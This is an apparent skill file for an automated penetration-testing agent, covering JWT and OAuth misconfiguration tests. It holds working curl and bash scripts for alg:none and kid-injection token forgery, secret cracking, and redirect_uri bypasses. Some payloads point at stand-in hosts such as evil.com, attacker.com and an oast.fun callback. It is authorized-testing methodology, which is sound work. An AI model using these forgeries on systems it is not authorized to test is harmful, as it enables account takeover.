---
skill_id: skill.family.jwt_oauth
name: JWT / OAuth Misconfiguration
version: 1.1.0
category: vulnerability_testing
family_id: jwt_oauth
phase_ids:
- P14
- P16
- P18
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- jwt_tool
optional_tools:
- nuclei-jwt
- curl-headers
fallback_tools:
- nuclei-jwt
- curl-headers
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.jwt_oauth
aliases:
- jwt
- oauth
- oauth2
- access token
- token leak
- alg none
- alg:none
- weak hs256
- redirect_uri bypass
- json web token
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica jwt_oauth (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

JWT / OAuth Misconfiguration — Token forjado aceito (alg:none, key confusion, segredo fraco).

Família canônica `jwt_oauth` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.jwt_oauth`.

# When To Use

- Fase(s) primária(s): P14
- Fases relacionadas: P14, P16, P18
- Gatilhos/aliases: jwt, oauth, oauth2, access token, token leak, alg none, alg:none, weak hs256

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `jwt_tool`

# Execution Strategy

1. decodificar header/claims e checar alg, kid, jku, exp, aud, iss
2. crack de segredo HS256 fraco (dicionário mínimo) — prova = assinatura válida forjada

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| jwt_tool | bateria alg:none/confusion/weak secret | stage 1 |

# Payload Candidates

- `alg=none`
- `RS256→HS256 confusion com chave pública`
- `kid injection`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: token forjado aceito pelo servidor (resposta autenticada)
- weak: token sem exp — má prática, não prova

Política de evidência: jwt: aceitação de token forjado é a única prova; má prática isolada = informational

# Validation Logic

- **Sinal de confirmação**: Token forjado aceito (alg:none, key confusion, segredo fraco).
- **Método seguro**: Forjar token de teste e confirmar aceitação — sem usar para ação real.
- **Ferramentas de confirmação**: `jwt_tool`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.jwt_oauth": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "jwt_oauth"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.jwt_oauth) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.jwt_oauth — JWT and OAuth2 Security Testing

> Fonte: `skills/vulnerability_testing/jwt_oauth.md` (superseded_by skill.family.jwt_oauth)

### Objective

Test JWT (JSON Web Token) implementations for signature bypass vulnerabilities and OAuth2 flows for authorization code theft, CSRF, and redirect_uri manipulation. JWT and OAuth weaknesses frequently lead to complete account takeover without knowledge of the victim's credentials.

### When To Use

Use when reports or memory mention:
- JWT-based authentication (`Authorization: Bearer eyJ...`)
- OAuth2 authorization flows (`/oauth/authorize`, `/oauth/callback`)
- `alg: none` JWT vulnerability
- Weak HS256 secret (brute-forceable)
- RS256 → HS256 algorithm confusion attack
- Missing or predictable `state` parameter in OAuth
- `redirect_uri` bypass or open redirect in OAuth flow
- PKCE missing or bypassable (`code_challenge` absent)
- JWT `kid` (key ID) injection pointing to attacker-controlled resource
- Authorization code reuse (code doesn't expire after first use)
- Token leakage in Referer header, logs, or error pages

### Preconditions

- JWT token from an authenticated session is available.
- OAuth application credentials (client_id) are obtainable from the application.
- At least two test accounts exist for cross-account token tests.

### Offensive Reasoning

- O que essa descoberta pode permitir? Forge tokens for any user, steal authorization codes, bypass MFA.
- Isso pode gerar pivo? Yes, forged JWT = admin access; stolen OAuth code = account takeover.
- Isso pode expor credenciais? Yes, JWT payload may contain user data; OAuth scopes may grant data access.
- Isso pode aumentar superficie? Yes, identifies auth flow boundaries and token validation gaps.
- Isso pode virar attack path? Yes, JWT forgery or OAuth CSRF → full account takeover.

Common HackerOne JWT/OAuth patterns (TOPAUTH + TOPACCOUNTTAKEOVER):
- **alg:none**: Change JWT header `alg` to `none`, strip signature → some servers accept the unsigned token.
- **HS256 weak secret**: Brute-force the HMAC secret with common wordlist → forge any token.
- **RS256 → HS256 confusion**: Server publishes RSA public key; attacker uses public key as HS256 secret → forge signed token.
- **`kid` injection**: `{"kid": "../../dev/null"}` → server tries to read signing key from `/dev/null` (empty) → allows empty-secret forgery.
- **OAuth missing `state`**: Authorization endpoint doesn't require or validate `state` → CSRF → attacker links their account.
- **`redirect_uri` manipulation**: `redirect_uri=https://target.com@evil.com/` → auth code sent to attacker.
- **Authorization code reuse**: Using the same `code` twice doesn't invalidate it → replay attack.
- **Token leakage in URL**: Auth code or access token in URL path → leaks via Referer header to analytics scripts.
- **PKCE bypass**: PKCE required but `code_verifier` isn't checked on token exchange → code stolen by attacker can be used.

### Execution Strategy

**HOW to decode and analyze a JWT:**
```bash
### Decode JWT header and payload (no verification needed — just base64)
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoidGVzdCIsInJvbGUiOiJ1c2VyIn0.SIGNATURE"

### Decode header
echo "${TOKEN%.*.*}" | cut -d'.' -f1 | base64 -d 2>/dev/null; echo
### Expected: {"alg":"HS256","typ":"JWT"}

### Decode payload
echo "${TOKEN%.*}" | cut -d'.' -f2 | base64 -d 2>/dev/null; echo
### Expected: {"user":"test","role":"user","exp":1234567890}

### Check for sensitive data in payload (PII, role claims, etc.)
### Check algorithm: HS256 (symmetric), RS256 (asymmetric), none (unsigned)
```

**HOW to test alg:none bypass:**
```bash
### Construct forged JWT with alg:none and modified payload
### All base64url-encoded (no padding)
HEADER=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr '+/' '-_' | tr -d '=')
PAYLOAD=$(echo -n '{"user":"admin","role":"admin","exp":9999999999}' | base64 | tr '+/' '-_' | tr -d '=')

### Three variants — some servers accept with/without trailing dot
TOKEN_NONE_DOT="${HEADER}.${PAYLOAD}."
TOKEN_NONE_NO_DOT="${HEADER}.${PAYLOAD}"
TOKEN_NONE_SPACE="${HEADER}.${PAYLOAD}. "

for forged_token in "$TOKEN_NONE_DOT" "$TOKEN_NONE_NO_DOT"; do
  echo "Testing alg:none token variant..."
  curl -s "https://target.com/api/admin" \
    -H "Authorization: Bearer $forged_token" \
    -w "\n--- STATUS: %{http_code} ---\n"
done
```

**HOW to test HS256 weak secret (requires jwt_tool or hashcat):**
```bash
### Option 1: jwt_tool brute force
### jwt_tool TOKEN -C -d /usr/share/seclists/Passwords/Common-Credentials/best1050.txt

### Option 2: hashcat with JWT format
### hashcat -a 0 -m 16500 TOKEN /usr/share/wordlists/rockyou.txt

### If secret found (e.g., "secret" or "password"):
### Forge a new token with modified payload using the found secret
### jwt_tool TOKEN -T -S hs256 -p "found_secret"
```

**HOW to test RS256 → HS256 algorithm confusion:**
```bash
### Step 1: Get the server's public key (often at /.well-known/jwks.json or /oauth/jwks)
curl -s "https://target.com/.well-known/jwks.json" | python3 -m json.tool

### Step 2: Convert RSA public key to PEM format (if not already in PEM)
### Step 3: Use the PEM as HMAC secret with HS256
### jwt_tool TOKEN -X k -pk public_key.pem
### This creates a token signed with the public key as HS256 secret
### If the server uses the key for both RS256 verification AND HS256 — confusion attack works
```

**HOW to test JWT kid injection:**
```bash
### If JWT header contains "kid" field, try path traversal
HEADER_KID=$(echo -n '{"alg":"HS256","typ":"JWT","kid":"../../dev/null"}' | base64 | tr '+/' '-_' | tr -d '=')
PAYLOAD=$(echo -n '{"user":"admin","role":"admin"}' | base64 | tr '+/' '-_' | tr -d '=')

### Sign with empty secret (since /dev/null is empty)
### jwt_tool TOKEN -T -I -hc kid -hv "../../dev/null" -S hs256 -p ""
```

**HOW to test OAuth missing state parameter:**
```bash
### Step 1: Start OAuth flow and capture the authorization URL
### Note the 'state' parameter value

### Step 2: Test if state is validated by using a different state value on callback
curl -s "https://target.com/oauth/callback?code=VALID_AUTH_CODE&state=ATTACKER_CHOSEN_VALUE" \
  | grep -i "error\|success\|token"
### If token issued with attacker-chosen state: state not validated → OAuth CSRF

### Step 3: Test if state is required at all
curl -s "https://target.com/oauth/callback?code=VALID_AUTH_CODE" \
  | grep -i "error\|success\|token"
### If token issued without state: no CSRF protection
```

**HOW to test redirect_uri bypass:**
```bash
### Legitimate redirect_uri
LEGIT_URI="https://target.com/oauth/callback"

### Test bypass variants
for uri in \
  "${LEGIT_URI}.attacker.com" \
  "https://attacker.com%2F@${LEGIT_URI#https://}" \
  "${LEGIT_URI/https:\//https://attacker.com%23}" \
  "${LEGIT_URI}/../../../redirect?url=https://attacker.com"; do
  
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://auth.target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=${uri}&response_type=code")
  echo "redirect_uri=$uri → HTTP $status"
done
```

**HOW to test authorization code reuse:**
```bash
### Step 1: Complete OAuth flow and capture the authorization code from callback URL
### Normally: https://target.com/callback?code=AUTH_CODE_HERE

### Step 2: Exchange code for token (first use)
curl -s -X POST "https://auth.target.com/oauth/token" \
  -d "grant_type=authorization_code&code=AUTH_CODE_HERE&redirect_uri=REDIRECT_URI&client_id=CLIENT_ID" \
  | tee first_exchange.txt

### Step 3: Exchange same code again (second use)
curl -s -X POST "https://auth.target.com/oauth/token" \
  -d "grant_type=authorization_code&code=AUTH_CODE_HERE&redirect_uri=REDIRECT_URI&client_id=CLIENT_ID" \
  | tee second_exchange.txt

### If second exchange returns a new token: code reuse allowed
### Per RFC 6749, code MUST be invalidated after first use
```

### Tool Mapping

- curl: token manipulation and flow testing.
- curl-headers: capture OAuth redirects and authorization headers.
- manual_review: assess JWT claims, signature algorithm, key management.
- manual_http_probe: browser-based OAuth flow capture (for redirect-heavy flows).

### Payload Candidates

JWT algorithm bypass variants:
```json
{"alg": "none", "typ": "JWT"}
{"alg": "NONE", "typ": "JWT"}
{"alg": "nOnE", "typ": "JWT"}
{"alg": "HS256", "kid": "../../dev/null"}
{"alg": "HS256", "kid": "http://attacker.com/key"}
```

OAuth state bypass payloads:
```
state=             (empty)
state=null
state=FIXED_VALUE  (same across all requests)
(no state parameter)
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Evidence must include: decoded JWT header/payload, forged token used, response to forged token, and negative control (original valid token response).

### Expected Evidence

For JWT tests:
- `jwt_header_decoded`: algorithm, typ, kid fields.
- `jwt_payload_decoded`: user claims, role, exp, iat.
- `bypass_technique`: alg:none / weak-secret / RS256→HS256 confusion / kid injection.
- `forged_token_used`: the exact forged token (truncated for evidence — never log full tokens).
- `forged_token_response`: server response to forged token — 200 with authenticated data = bypass confirmed.
- `negative_control`: original valid token returns 200; expired/modified token returns 401.

For OAuth tests:
- `state_validation_result`: whether state parameter is validated on callback.
- `redirect_uri_bypass_result`: which bypass technique worked (if any).
- `code_reuse_result`: whether second code exchange succeeds.
- `token_leakage_check`: whether access token appears in URL, Referer header, or logs.

**HOW to confirm JWT bypass:**
- Forged token returns 200 with authenticated content → bypass confirmed.
- NOT a bypass: 401 Unauthorized, 403 Forbidden, "invalid token" error.

### Validation Logic

**HOW to validate — step by step:**

1. **Decode the JWT**: Identify algorithm, claims, and key hints.
2. **Test alg:none**: Send forged token with `alg:none`; confirm server response.
3. **Test weak secret**: Use jwt_tool or hashcat with common wordlists.
4. **For OAuth**: Capture the authorization URL; test state validation and redirect_uri bypass.
5. **Run negative control**: Send an expired token → expect 401. This confirms the endpoint IS checking tokens.

Status decisions:
- `validated`: Forged JWT accepted by server (200 + authenticated content) OR OAuth code exchanged to token with attacker-controlled state OR redirect_uri bypass sent code to external domain.
- `partial`: JWT algorithm weakness detected (alg:none header accepted in parsing) but server rejects unsigned tokens OR OAuth state not validated but no real code theft executed.
- `inconclusive`: All forged tokens rejected; OAuth flow properly validates state and redirect_uri.
- `blocked`: No JWT token obtainable; OAuth client credentials not available; human review required for exploitation.

### Retry Strategy

For JWT: try case variants of "none" (`NONE`, `nOnE`). Try JWT with empty signature (only two dots). Try JSON with extra whitespace in header.

For OAuth: try GET vs POST for token exchange. Try adding `prompt=none` to authorization URL. Test refresh token reuse.

#### reddelexc Techniques (2.1.0)

##### IDN Homograph Attack on redirect_uri (Apple IDN bypass)
```
### Legitimate: redirect_uri=https://myapp.apple.com/callback
### Attacker registers: аpple.com (Cyrillic а U+0430 looks identical to Latin a)
### OAuth server validates prefix but doesn't normalize Unicode
redirect_uri=https://аpple.com/callback  # а = U+0430, not ASCII a
```
Test: URL-encode Cyrillic/Greek homograph characters in redirect_uri and observe if OAuth server validates the visual vs canonical hostname.

##### Referer Header OAuth Token Leakage
After OAuth callback, the `code` or `access_token` may appear in the URL and get sent in the Referer header when the page loads third-party resources (analytics, fonts, ads):
```bash
### Check if OAuth callback URL contains token AND page loads external resources
### If so, the Referer header leaks the token to third parties
curl -sS 'https://target.com/oauth/callback?code=AUTHCODE&state=XYZ' |   grep -i 'src=\|href=\|action=' | grep 'http'
```

##### SSRF via OAuth `kid` Parameter Injection
JWTs signed with RS256 may include a `kid` (Key ID) that the server uses to fetch the signing key:
```json
{"alg": "RS256", "kid": "http://CALLBACK.oast.fun/key", "typ": "JWT"}
```
If the server fetches the `kid` URL → SSRF via JWT header injection.

##### Race Condition in OAuth Code Exchange
OAuth authorization codes must be single-use and atomically invalidated:
```bash
### Send the same code in parallel requests
AUTH_CODE="obtained_from_oauth_flow"
for i in 1 2 3 4 5; do
  curl -sS -X POST https://target.com/oauth/token     -d "code=$AUTH_CODE&grant_type=authorization_code" &
done; wait
```
If multiple tokens are returned → code replay vulnerability.

### Chaining Opportunities

- JWT forgery → admin access → full account compromise.
- OAuth CSRF (missing state) → attacker links victim's account to attacker's identity.
- OAuth redirect_uri bypass → auth code theft → account takeover.
- JWT `kid` injection → SSRF (kid pointing to external URL).
- Weak JWT secret → forge tokens for any user ID in payload.

### False Positive Controls

- Negative control: expired/modified legitimate token must return 401.
- Forged token: confirm the 200 response contains the user data matching the forged payload claims.
- OAuth: confirm state validation is truly absent — not just that your specific state value was accepted.

### Post-Execution Updates

Update auth-token memory, JWT weakness hypotheses, OAuth flow boundaries and human review queue.

#### Changelog

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: IDN homograph redirect_uri bypass, Referer header token leak, SSRF via JWT kid, OAuth code race condition from reddelexc TOPAUTH/TOPOPENREDIRECT.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 1.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: initial_skill
- Added learning: alg:none, HS256 weak secret, RS256→HS256 confusion, kid injection, OAuth missing state, redirect_uri bypass, code reuse, token leakage patterns from TOPAUTH and TOPACCOUNTTAKEOVER.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
